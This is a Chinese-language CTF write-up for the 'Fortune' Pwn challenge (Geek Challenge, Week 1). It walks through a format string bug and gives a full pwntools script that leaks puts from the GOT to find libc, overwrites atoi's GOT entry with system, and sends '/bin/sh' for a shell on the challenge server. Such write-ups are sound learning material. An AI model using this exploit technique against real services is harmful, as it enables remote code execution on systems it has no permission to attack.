---
title: "Fortune｜极客大挑战 WP"
date: "2026-12-12T00:00:00+08:00"
draft: false
summary: "第十七届极客大挑战 Pwn / Week1，Fortune 解题记录。"
description: "第十七届极客大挑战 · Pwn / Week1"
author: "Shamirsol / Stimecho"
categories: ["日常学习"]
tags: ["CTF", "Pwn", "极客大挑战"]
competition: "geek-17"
competition_order: 2
challenge: "Fortune"
discipline: "Pwn"
week: "Week1"
ShowToc: true
ShowPostNavLinks: true
---

一位漂亮的姑娘告诉我这是一道面板题，这位姑娘名为IDA。

好了不玩抽象了，我们来分析一波程序：

![Fortune 解题截图 1](ed4d41807bb0ad4d1cdd817f18751c9b.png)

面板题无非就是找泄露利用泄露，或者说PWN都是如此，学习机制，寻找漏洞，联系机制，利用漏洞。额，但这题…ez_fmt

![Fortune 解题截图 2](f9fff5442ed0db95a3facf0b9aac7de2.png)

泄露和任意写随便来吧，不过这里我需要查查保护，是的，我想改got表了

![Fortune 解题截图 3](a4eb6a1e261a2ed6038f4785943bcc7e.png)

完全可以（男人满意）

```python
from pwn import *
context(arch = 'amd64' , os = 'Linux')
e = ELF('./chall')
libc = ELF('./libc.so.6')
io = remote('nc1.ctfplus.cn', 32061)

# 用 %s 读 puts 的 GOT 项,拿到 libc 里 puts 的真实地址
io.sendlineafter(b'> ', b'3')
io.sendlineafter(b'speak your wish> ', b'%9$sAAAA' + p64(e.got['puts']))
io.recvuntil(b'your fortune: ')
puts_addr = u64(io.recvline()[:6].ljust(8, b'\x00'))
libc_base = puts_addr - libc.sym['puts']

# 菜单每次都 atoi,把它的 GOT 改成 system,下次输入就执行命令，还会把我的输入当参数
system = libc_base + libc.sym['system']
io.sendlineafter(b'> ', b'3')
io.sendlineafter(b'speak your wish> ', fmtstr_payload(8, {e.got['atoi']: system}, write_size = 'byte'))

io.sendlineafter(b'> ', b'/bin/sh')
io.interactive()

```

随便找个函数泄露下libc基址，我这里选的puts，然后去找system的地址把got表换掉就行，fmtstr太好用了

这里你可能会问：欸兄弟，你怎么知道要读%9的地方？其实之前有一个%p * 100的脚本读栈读出来的，但是因为我的WP是事后补齐，单独截图有些麻烦，也没什么必要，输入一堆%p然后瞅着特征值去判断，我是这样的。比如000结尾的大概率是基址，符合页对齐，00结尾的看看位置可能是cancary值，这个网上能查到，我不进行复制操作了。
